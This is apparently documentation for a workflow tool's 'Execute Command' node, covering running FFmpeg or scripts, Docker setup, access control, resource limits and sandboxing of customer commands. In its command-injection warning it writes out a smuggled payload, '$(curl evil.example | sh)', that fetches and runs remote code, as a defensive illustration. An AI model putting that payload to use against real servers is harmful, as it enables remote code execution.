---
title: Execute Command
description: Run a program such as FFmpeg on KilasFlow's own server from a workflow, without giving a shell to whoever sends it data.
---

The **Execute Command** node (`kilasflow.executeCommand`) runs a program on the server,
such as FFmpeg or a script of yours, and goes on with what it printed.

:::caution[Whoever can edit a workflow there can run commands on your server]
A command runs as KilasFlow's own user and reaches what that user reaches: its files,
its database, its network. Give an account in the server's own workspace only to people
you would give a shell. Run KilasFlow as a user of its own, never as root.
:::

## Run it in Docker

The published image has no shell and no FFmpeg, so the node does not run there. This
builds and starts an image that has them:

```sh
docker compose -f compose.yaml -f compose.commands.yaml up -d --build
```

Name more Debian packages in `.env`, and build again:

```sh
KILASFLOW_COMMANDS_PACKAGES=imagemagick python3
```

A command reaches the container, not the machine around it. The image keeps files in
`/app/data/files`, on the data volume, and takes files up to 128 MiB. Without it, the
server's defaults are 8 MiB for a download (`outbound.max_response_bytes`) and 16 MiB
for a stored file (`binary.max_bytes`), too little for most videos.

## Use it

| Field | What it takes |
| --- | --- |
| **Run** | A shell command, or a program and its arguments. |
| **Command** | One or more lines for `/bin/sh`. |
| **Program**, **Arguments** | The program's name or path, and one argument to a row. No shell reads them, so an argument can hold any text. |
| **Variables** | Environment variables for the command, for text that comes from somewhere else. |
| **Execute once** | On, it runs for the first item. Off, for each item, one after another. |
| **Options** | Text for the standard input, a time limit, and **Never error**. |

It answers with one item:

```json
{ "exitCode": 0, "stdout": "…", "stderr": "…" }
```

An exit code other than 0 fails the node, unless **Never error** is on.

A command starts in the workspace's own files folder, the one **Read/Write Files from
Disk** uses. Write `in.mp4` with that node, run `ffmpeg -y -i in.mp4 out.mp4`, and read
`out.mp4` back. The folder is `files.root` with the workspace's name below it. Without
`files.root` it is below `commands.root`, and Read/Write Files from Disk is off.

Two runs at once share that folder. Put `$RUN` in the file names, with a variable `RUN`
set to `{{ $execution.id }}`.

### Never put somebody else's text into the command

An expression in **Command** becomes part of what the shell reads. Take this command:

```sh
echo "{{ $json.message }}" >> log.txt
```

A chat message of `$(curl evil.example | sh)` is then not logged. It is run. Quotes do
not help, because the text can hold a quote too.

:::danger[Anybody who can send that text can then run programs on your server]
They need no account. It is enough that a workflow with such a command is active. The
text can come from a webhook, a form, a chat, an e-mail, a sheet others can edit, an AI
model, or the items another workflow or a scoped key hands to a sub-workflow.
:::

Put such text in one of these:

- **Variables.** Add `MESSAGE` with the value `{{ $json.message }}`, and write
  `"$MESSAGE"` in the command, quotes included:

  ```sh
  printf '%s\n' "$MESSAGE" >> log.txt
  ```

- **Program and arguments.** Each argument arrives as it is. Put `--` before one that
  comes from outside if the program knows it, because many read text that starts with
  `-` as an option.
- **Standard input**, for a program that reads it.

The program can still misread the text. FFmpeg's filters have special characters, and a
file name can hold `../`.

## Who has it

| Workspace | Execute Command |
| --- | --- |
| The server's own: `default`, or the one `auth.bootstrap_tenant` names | Is there once the server has an owner, unless it [ran without a sign-in](#a-server-that-ran-without-a-sign-in) |
| A customer's, made through the [tenant API](/operate/tenants/) | Is not there until you [grant it](#give-it-to-a-customers-workspace) |
| An [embedded editor](/guides/embedding/) or a [scoped API key](/operate/tenants/), in any workspace | Cannot place it, or run a workflow that has it by itself |

Keep customers out of the server's own workspace. Two kinds of access to it can still
start commands you wrote, with input of their own:

- An embedded editor can call a sub-workflow that you publish and grant to it.
- A scoped key that is not bound to one workflow can call every active workflow, from an
  Execute Sub-workflow node or on a schedule. Give such a key only to somebody who may start
  all of them.

`KILASFLOW_COMMANDS_MODE=off` switches the node off for everybody. If you name it in
[`nodes.deny`](/guides/tenant-scoped-nodes/#allowing-or-denying-built-in-nodes), a
workflow that has it cannot be activated.

### A server that ran without a sign-in

No command runs on a server that asks nobody to sign in, because anybody who reaches its
port could start one. On a machine that only you can reach, set
`KILASFLOW_COMMANDS_MODE=on`.

A workflow, a waiting run or an API key from that time stays when you create the owner
account. If somebody else reached the server then, those would have a shell on it. So
commands stay off on a server that ever ran without a sign-in, and on one upgraded from
0.1.0. When you have an owner account:

1. Look through the workflows, the active ones first, and the API keys. Remove what you
   do not know.
2. Set `KILASFLOW_COMMANDS_MODE=on` and restart the server.

Give every process of the server the same `auth.enabled`. An API without a sign-in
beside a worker with one lets anybody write what the worker runs.

## What a command can read

A command's environment has `PATH`, `HOME`, `USER`, `LOGNAME`, `LANG`, `LC_ALL`, `TZ`,
`TMPDIR`, and what you name in `commands.variables`. The server's settings, such as the
encryption key, are not in it.

That does not stop somebody who can edit the workflow. A command in the server's own
workspace can read every file the server's user can, such as `config.yaml` or the
database.

## Limits

| Setting | Default | What it does |
| --- | --- | --- |
| `commands.timeout` | 30 minutes | Ends a command and everything it started. |
| `commands.max_output_bytes` | 1 MiB | More on the standard output ends it. Of the standard error the end is kept. |
| `commands.max_memory_mb` | 2048 | For the command and all it started together. |
| `commands.max_processes` | 256 | The same. A customer's command may have four threads for each, or [fewer](#give-it-to-a-customers-workspace). |
| `commands.max_concurrent` | 4 | Commands at once. The next one waits, on its workflow's time. |

- **A run ends after two minutes**, and its command with it, unless you raise the limit
  in the workflow's settings. Rendering often needs more.
- One file can be 2 GiB at most, and only the server's user can read it.
- A command has no terminal, so `sudo` cannot ask for a password.
- Everything a command starts ends with it, also in the background.
- If the server is killed, the run starts again when it is back, so a command may run
  twice. Let it write over its result (`ffmpeg -y`).

## Give it to a customer's workspace

This needs Linux 6.12 or newer and a server that does not run as root. Anywhere else a
customer's command is refused, and the owner's still run. Name the node and the
workspace in the configuration:

```yaml
nodes:
  grant:
    - kilasflow.executeCommand=acme
```

Or in that tenant's settings, which only the operator can write:

```sh
curl -X PATCH "$KILASFLOW_URL/api/v1/tenants/acme" \
  -H "Authorization: Bearer $OPERATOR_KEY" -H "Content-Type: application/json" \
  -d '{"settings":{"nodes":{"grant":["kilasflow.executeCommand"]}}}'
```

A customer's command reaches that workspace's folder, a temporary folder of its own and
the system's programs. It has no network, and cannot see the server's files, another
workspace's, or their processes. These risks stay:

- **Disk space.** Nothing limits a workspace's folder. Put `files.root` and
  `commands.root` on a volume of their own, so that a full one does not stop the
  database.
- **The processor.** A command can use every core until its time limit. Limit the
  container or the service.
- **Memory.** The limit is checked five times a second, and a program can hide memory
  from it, in filled pipes for example. Give the container or the service a limit too,
  as `compose.commands.yaml` does. The kernel then ends the command and not the server.
- **Processes.** While one command starts very many, another one, yours included, can
  fail with "too many processes run beside KilasFlow", or be refused a process. Run it
  again.
- **The kernel.** A command runs on the server's own kernel. For customers you do not
  know, a machine or container of its own is safer.

To leave room for processes and threads:

- Run KilasFlow as a user that nothing else on the machine has, another KilasFlow
  container included. Linux counts processes for each user, also across containers.
- Give the container a `pids_limit`, as `compose.commands.yaml` does. With 4096, every
  customer's command can count on about 300 threads, and with 1024 on about 65. Less is
  too small for customers. About a third of the limit is shared by
  `commands.max_concurrent` commands. Without one, commands stay within about a third of
  what the machine's memory can hold.
- FFmpeg starts a few threads for every core. On a machine with many cores, raise the
  limit or give FFmpeg `-threads 4`.

## Templates from n8n

n8n's Execute Command imports as this node. Check that its programs and paths exist
where KilasFlow runs. A command with an expression is imported as written and pointed
out, for the reason [above](#never-put-somebody-elses-text-into-the-command).

A template that renders a video usually needs the image above, `files.root`, and larger
`outbound.max_response_bytes` and `binary.max_bytes`.
